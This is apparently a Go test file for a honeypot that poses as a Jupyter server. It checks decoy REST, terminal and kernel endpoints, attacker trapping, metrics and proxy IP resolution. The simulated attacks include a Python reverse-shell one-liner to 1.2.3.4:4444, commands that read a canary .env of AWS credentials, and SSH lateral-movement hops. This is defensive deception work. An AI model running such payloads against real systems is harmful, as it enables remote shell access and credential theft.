package microverse

import (
	"bufio"
	"crypto/rand"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"strings"
	"sync"
	"testing"
	"time"
)

// Minimal RFC 6455 test client (masked client->server frames) to verify our WebSocket server end-to-end.
type testWSClient struct {
	conn net.Conn
	br   *bufio.Reader
}

func dialTestWS(t *testing.T, serverURL, wsPath string) *testWSClient {
	t.Helper()
	addr := strings.TrimPrefix(serverURL, "http://")
	conn, err := net.DialTimeout("tcp", addr, 3*time.Second)
	if err != nil {
		t.Fatalf("dial %s: %v", addr, err)
	}
	var keyBytes [16]byte
	_, _ = rand.Read(keyBytes[:])
	key := base64.StdEncoding.EncodeToString(keyBytes[:])

	req := fmt.Sprintf("GET %s HTTP/1.1\r\nHost: %s\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: %s\r\nSec-WebSocket-Version: 13\r\n\r\n",
		wsPath, addr, key)
	if _, err := io.WriteString(conn, req); err != nil {
		_ = conn.Close()
		t.Fatalf("write handshake: %v", err)
	}
	br := bufio.NewReader(conn)
	statusLine, err := br.ReadString('\n')
	if err != nil || !strings.Contains(statusLine, "101") {
		_ = conn.Close()
		t.Fatalf("expected 101 Switching Protocols, got %q (err=%v)", statusLine, err)
	}
	for {
		line, err := br.ReadString('\n')
		if err != nil {
			_ = conn.Close()
			t.Fatalf("read header: %v", err)
		}
		if line == "\r\n" {
			break
		}
	}
	return &testWSClient{conn: conn, br: br}
}

func (c *testWSClient) Close() { _ = c.conn.Close() }

func (c *testWSClient) WriteText(t *testing.T, msg string) {
	t.Helper()
	payload := []byte(msg)
	var mask [4]byte
	_, _ = rand.Read(mask[:])

	var hdr []byte
	hdr = append(hdr, 0x80|wsOpText)
	switch {
	case len(payload) < 126:
		hdr = append(hdr, 0x80|byte(len(payload)))
	case len(payload) <= 0xFFFF:
		hdr = append(hdr, 0x80|126)
		var ext [2]byte
		binary.BigEndian.PutUint16(ext[:], uint16(len(payload)))
		hdr = append(hdr, ext[:]...)
	default:
		t.Fatalf("payload too large in test")
	}
	hdr = append(hdr, mask[:]...)
	masked := make([]byte, len(payload))
	for i := range payload {
		masked[i] = payload[i] ^ mask[i%4]
	}
	if _, err := c.conn.Write(append(hdr, masked...)); err != nil {
		t.Fatalf("ws write: %v", err)
	}
}

func (c *testWSClient) ReadText(t *testing.T) string {
	t.Helper()
	_ = c.conn.SetReadDeadline(time.Now().Add(3 * time.Second))
	var hdr [2]byte
	if _, err := io.ReadFull(c.br, hdr[:]); err != nil {
		t.Fatalf("ws read hdr: %v", err)
	}
	length := uint64(hdr[1] & 0x7F)
	switch length {
	case 126:
		var ext [2]byte
		if _, err := io.ReadFull(c.br, ext[:]); err != nil {
			t.Fatalf("ws read len16: %v", err)
		}
		length = uint64(binary.BigEndian.Uint16(ext[:]))
	case 127:
		var ext [8]byte
		if _, err := io.ReadFull(c.br, ext[:]); err != nil {
			t.Fatalf("ws read len64: %v", err)
		}
		length = binary.BigEndian.Uint64(ext[:])
	}
	buf := make([]byte, int(length))
	if _, err := io.ReadFull(c.br, buf); err != nil {
		t.Fatalf("ws read payload: %v", err)
	}
	return string(buf)
}

func TestJupyterDecoyRESTTerminalAndKernel(t *testing.T) {
	metrics := NewMetrics()
	var trapMu sync.Mutex
	trappedIPs := map[netip.Addr]bool{}

	jup := NewJupyterServer("prod-gpu-01", metrics, nil, func(ip netip.Addr, _ string) bool {
		trapMu.Lock()
		defer trapMu.Unlock()
		if trappedIPs[ip] {
			return false
		}
		trappedIPs[ip] = true
		return true
	})

	ts := httptest.NewServer(jup.Handler())
	defer ts.Close()

	// 1. Probe /api and /api/kernelspecs -> triggers auto-trap and looks like Jupyter Server 2.14.2.
	resp, err := http.Get(ts.URL + "/api")
	if err != nil {
		t.Fatalf("GET /api: %v", err)
	}
	defer resp.Body.Close()
	if resp.Header.Get("Server") != "TornadoServer/6.4.1" {
		t.Fatalf("unexpected Server header: %q", resp.Header.Get("Server"))
	}
	var apiVer map[string]string
	if err := json.NewDecoder(resp.Body).Decode(&apiVer); err != nil || apiVer["version"] != jupyterServerVersion {
		t.Fatalf("unexpected /api payload: %+v err=%v", apiVer, err)
	}

	trapMu.Lock()
	if len(trappedIPs) != 1 {
		t.Fatalf("expected attacker IP to be auto-trapped, got %v", trappedIPs)
	}
	trapMu.Unlock()

	// 2. Check /tree serves the real Notebook 6 frontend (embedded assets,
	// real template markers) — the file listing itself renders client-side
	// from /api/contents (covered by the Contents API assertions below).
	treeResp, err := http.Get(ts.URL + "/tree")
	if err != nil {
		t.Fatalf("GET /tree: %v", err)
	}
	treeBody, _ := io.ReadAll(treeResp.Body)
	treeResp.Body.Close()
	for _, marker := range []string{
		`data-terminals-available="True"`,
		`data-server-root="/srv/inference"`,
		`/static/tree/js/main.min.js`,
		`/static/style/style.min.css`,
		"Home Page - Select or create a notebook",
	} {
		if !strings.Contains(string(treeBody), marker) {
			t.Fatalf("/tree missing real-notebook marker %q", marker)
		}
	}

	// The real static frontend must be served.
	for _, asset := range []string{"/static/style/style.min.css", "/static/tree/js/main.min.js", "/static/base/images/logo.png", "/favicon.ico", "/robots.txt", "/custom/custom.css"} {
		resp, err := http.Get(ts.URL + asset)
		if err != nil {
			t.Fatalf("GET %s: %v", asset, err)
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != 200 || len(body) == 0 {
			t.Fatalf("static asset %s: status=%d len=%d", asset, resp.StatusCode, len(body))
		}
	}

	// 3. Contents API: list /srv/inference, read canary .env, and upload a payload file.
	contentsResp, err := http.Get(ts.URL + "/api/contents/.env")
	if err != nil {
		t.Fatalf("GET /api/contents/.env: %v", err)
	}
	var envModel map[string]any
	_ = json.NewDecoder(contentsResp.Body).Decode(&envModel)
	contentsResp.Body.Close()
	if contentStr, _ := envModel["content"].(string); !strings.Contains(contentStr, DecoyAWSAccessKeyID) {
		t.Fatalf("expected canary .env via Contents API, got %+v", envModel)
	}

	putReq, _ := http.NewRequest(http.MethodPut, ts.URL+"/api/contents/stage1.sh", strings.NewReader(`{"type":"file","format":"text","content":"echo hello_from_stage1\n"}`))
	putReq.Header.Set("Content-Type", "application/json")
	putResp, err := http.DefaultClient.Do(putReq)
	if err != nil || putResp.StatusCode != http.StatusCreated {
		t.Fatalf("PUT /api/contents/stage1.sh failed: err=%v status=%v", err, putResp)
	}
	putResp.Body.Close()

	// 4. Terminals REST + WebSocket (terminado): hop prod-gpu-01 -> slurm-ctl-01 -> model-vault-01.
	termResp, err := http.Post(ts.URL+"/api/terminals", "application/json", nil)
	if err != nil {
		t.Fatalf("POST /api/terminals: %v", err)
	}
	var termInfo jupyterTerminal
	_ = json.NewDecoder(termResp.Body).Decode(&termInfo)
	termResp.Body.Close()
	if termInfo.Name != "1" {
		t.Fatalf("expected terminal name 1, got %q", termInfo.Name)
	}

	termWS := dialTestWS(t, ts.URL, "/terminals/websocket/1")
	setupMsg := termWS.ReadText(t)
	if !strings.Contains(setupMsg, `"setup"`) {
		t.Fatalf("expected terminado setup frame, got %s", setupMsg)
	}
	bannerMsg := termWS.ReadText(t)
	if !strings.Contains(bannerMsg, "prod-gpu-01") {
		t.Fatalf("expected prod-gpu-01 banner/prompt, got %s", bannerMsg)
	}

	runTermCmd := func(cmd string) string {
		b, _ := json.Marshal([]string{"stdin", cmd + "\r"})
		termWS.WriteText(t, string(b))
		return termWS.ReadText(t)
	}
	if out := runTermCmd("cat /srv/inference/stage1.sh"); !strings.Contains(out, "hello_from_stage1") {
		t.Fatalf("expected REST-uploaded file visible in Jupyter terminal, got %s", out)
	}
	if out := runTermCmd("ssh slurm-ctl-01"); !strings.Contains(out, "slurm-ctl-01") {
		t.Fatalf("expected hop to slurm-ctl-01, got %s", out)
	}
	if out := runTermCmd("ssh model-vault-01"); !strings.Contains(out, "model-vault-01") {
		t.Fatalf("expected nested hop to model-vault-01, got %s", out)
	}
	_ = runTermCmd("exit")
	_ = runTermCmd("exit")
	exitFrame := runTermCmd("exit")
	if !strings.Contains(exitFrame, "logout") {
		t.Fatalf("expected logout on exit, got %s", exitFrame)
	}
	discFrame := termWS.ReadText(t)
	if !strings.Contains(discFrame, `"disconnect"`) {
		t.Fatalf("expected terminado disconnect frame, got %s", discFrame)
	}
	termWS.Close()

	// 5. Kernels REST + WebSocket (Jupyter Wire Protocol v5.3).
	kResp, err := http.Post(ts.URL+"/api/kernels", "application/json", strings.NewReader(`{"name":"python3"}`))
	if err != nil {
		t.Fatalf("POST /api/kernels: %v", err)
	}
	var kernel jupyterKernel
	_ = json.NewDecoder(kResp.Body).Decode(&kernel)
	kResp.Body.Close()
	if kernel.ID == "" {
		t.Fatalf("expected kernel ID")
	}

	kWS := dialTestWS(t, ts.URL, "/api/kernels/"+kernel.ID+"/channels")
	sendKernelMsg := func(msgType string, content map[string]any) {
		msg := jupyterWireMsg{
			Channel: "shell",
			Header: jupyterHeader{
				MsgID:    newUUID(),
				Username: "attacker",
				Session:  "sess1",
				Date:     time.Now().UTC().Format(time.RFC3339Nano),
				MsgType:  msgType,
				Version:  "5.3",
			},
			ParentHeader: map[string]any{},
			Metadata:     map[string]any{},
			Content:      content,
		}
		b, _ := json.Marshal(msg)
		kWS.WriteText(t, string(b))
	}
	readUntilIdle := func() []jupyterWireMsg {
		var msgs []jupyterWireMsg
		for {
			raw := kWS.ReadText(t)
			var m jupyterWireMsg
			if err := json.Unmarshal([]byte(raw), &m); err != nil {
				t.Fatalf("decode kernel msg: %v", err)
			}
			msgs = append(msgs, m)
			if m.Header.MsgType == "status" && m.Content["execution_state"] == "idle" {
				return msgs
			}
		}
	}

	// kernel_info_request
	sendKernelMsg("kernel_info_request", map[string]any{})
	infoMsgs := readUntilIdle()
	sawInfo := false
	for _, m := range infoMsgs {
		if m.Header.MsgType == "kernel_info_reply" && m.Content["protocol_version"] == "5.3" {
			sawInfo = true
		}
	}
	if !sawInfo {
		t.Fatalf("missing kernel_info_reply: %+v", infoMsgs)
	}

	// execute_request: PyTorch GPU probe
	sendKernelMsg("execute_request", map[string]any{"code": "import torch\ntorch.cuda.device_count()"})
	gpuMsgs := readUntilIdle()
	sawEight := false
	for _, m := range gpuMsgs {
		if m.Header.MsgType == "execute_result" {
			if data, ok := m.Content["data"].(map[string]any); ok && data["text/plain"] == "8" {
				sawEight = true
			}
		}
	}
	if !sawEight {
		t.Fatalf("expected 8 GPUs from torch.cuda.device_count(), got %+v", gpuMsgs)
	}

	// execute_request: os.system canary read + %%bash lateral ssh exec
	sendKernelMsg("execute_request", map[string]any{"code": "import os\nos.system('cat /srv/inference/.env')"})
	envMsgs := readUntilIdle()
	sawCanary := false
	for _, m := range envMsgs {
		if m.Header.MsgType == "stream" && strings.Contains(fmt.Sprint(m.Content["text"]), DecoyAWSAccessKeyID) {
			sawCanary = true
		}
	}
	if !sawCanary {
		t.Fatalf("expected canary output from os.system, got %+v", envMsgs)
	}

	sendKernelMsg("execute_request", map[string]any{"code": "%%bash\nssh slurm-ctl-01 'sinfo'"})
	sinfoMsgs := readUntilIdle()
	sawSlurm := false
	for _, m := range sinfoMsgs {
		if m.Header.MsgType == "stream" && strings.Contains(fmt.Sprint(m.Content["text"]), "prod-gpu-[01-64]") {
			sawSlurm = true
		}
	}
	if !sawSlurm {
		t.Fatalf("expected sinfo output from %%bash ssh exec, got %+v", sinfoMsgs)
	}

	// execute_request: reverse shell payload gets blocked safely
	sendKernelMsg("execute_request", map[string]any{"code": "import socket,pty; s=socket.socket(); s.connect(('1.2.3.4',4444)); pty.spawn('/bin/sh')"})
	revMsgs := readUntilIdle()
	sawTimeout := false
	for _, m := range revMsgs {
		if m.Header.MsgType == "error" && m.Content["ename"] == "TimeoutError" {
			sawTimeout = true
		}
	}
	if !sawTimeout {
		t.Fatalf("expected TimeoutError on reverse shell payload, got %+v", revMsgs)
	}
	kWS.Close()

	// Allow server goroutines to finish EndSession cleanup.
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		if metrics.Snapshot().SessionsActive == 0 {
			break
		}
		time.Sleep(10 * time.Millisecond)
	}

	// 6. Verify unified telemetry & Prometheus exposition.
	snap := metrics.Snapshot()
	if snap.JupyterTrapsTotal != 1 {
		t.Fatalf("expected 1 jupyter auto-trap, got %d", snap.JupyterTrapsTotal)
	}
	if snap.JupyterKernelsCreated != 1 || snap.JupyterKernelExecs != 4 || snap.JupyterTerminalsCreated != 1 {
		t.Fatalf("unexpected jupyter metrics: %+v", snap)
	}
	if snap.SessionsTotal != 2 || snap.MaxHopDepth != 2 || snap.CanaryFilesReadTotal < 2 || snap.LateralExecsTotal < 1 {
		t.Fatalf("unexpected aggregate microverse metrics: %+v", snap)
	}
	prom := metrics.RenderPrometheus()
	for _, want := range []string{
		"djinn_jupyter_requests_total ",
		"djinn_jupyter_kernels_created_total 1",
		"djinn_jupyter_kernel_execs_total 4",
		"djinn_jupyter_terminals_created_total 1",
		"djinn_jupyter_traps_total 1",
	} {
		if !strings.Contains(prom, want) {
			t.Fatalf("missing %q in prometheus metrics:\n%s", want, prom)
		}
	}
}

func TestJupyterTrustedProxyClientIP(t *testing.T) {
	t.Run("resolveClientIP", func(t *testing.T) {
		cases := []struct {
			name       string
			remoteAddr string
			headers    map[string]string
			want       string
		}{
			{
				name:       "loopback trusts X-Real-IP over spoofed CF-Connecting-IP",
				remoteAddr: "127.0.0.1:41234",
				headers: map[string]string{
					"X-Real-IP":        "203.0.113.42",
					"CF-Connecting-IP": "8.8.8.8",
					"X-Forwarded-For":  "1.1.1.1, 203.0.113.42",
				},
				want: "203.0.113.42",
			},
			{
				name:       "loopback falls back to rightmost public XFF hop",
				remoteAddr: "127.0.0.1:41235",
				headers: map[string]string{
					"X-Forwarded-For": "198.51.100.1, 203.0.113.77",
				},
				want: "203.0.113.77",
			},
			{
				name:       "private proxy trusts CF-Connecting-IP when X-Real-IP absent",
				remoteAddr: "10.0.0.5:55555",
				headers: map[string]string{
					"CF-Connecting-IP": "198.51.100.25",
				},
				want: "198.51.100.25",
			},
			{
				name:       "public direct scanner cannot spoof forwarded headers",
				remoteAddr: "198.51.100.9:51234",
				headers: map[string]string{
					"X-Real-IP":        "8.8.8.8",
					"CF-Connecting-IP": "1.1.1.1",
					"X-Forwarded-For":  "9.9.9.9",
				},
				want: "198.51.100.9",
			},
			{
				name:       "loopback without forwarded headers stays loopback",
				remoteAddr: "127.0.0.1:40000",
				want:       "127.0.0.1",
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				req := httptest.NewRequest(http.MethodGet, "/api", nil)
				req.RemoteAddr = tc.remoteAddr
				for k, v := range tc.headers {
					req.Header.Set(k, v)
				}
				if got := resolveClientIP(req); got != tc.want {
					t.Fatalf("resolveClientIP() = %q, want %q", got, tc.want)
				}
			})
		}
	})

	t.Run("proxied request traps real attacker IP", func(t *testing.T) {
		var trapped []netip.Addr
		jup := NewJupyterServer("prod-gpu-01", NewMetrics(), nil, func(ip netip.Addr, _ string) bool {
			trapped = append(trapped, ip)
			return true
		})

		req := httptest.NewRequest(http.MethodGet, "/api", nil)
		req.RemoteAddr = "127.0.0.1:49999"
		req.Header.Set("X-Real-IP", "203.0.113.88")
		rr := httptest.NewRecorder()
		jup.Handler().ServeHTTP(rr, req)

		if rr.Code != http.StatusOK {
			t.Fatalf("expected 200 OK, got %d", rr.Code)
		}
		if len(trapped) != 1 || trapped[0].String() != "203.0.113.88" {
			t.Fatalf("expected trapped IP 203.0.113.88, got %v", trapped)
		}
	})
}

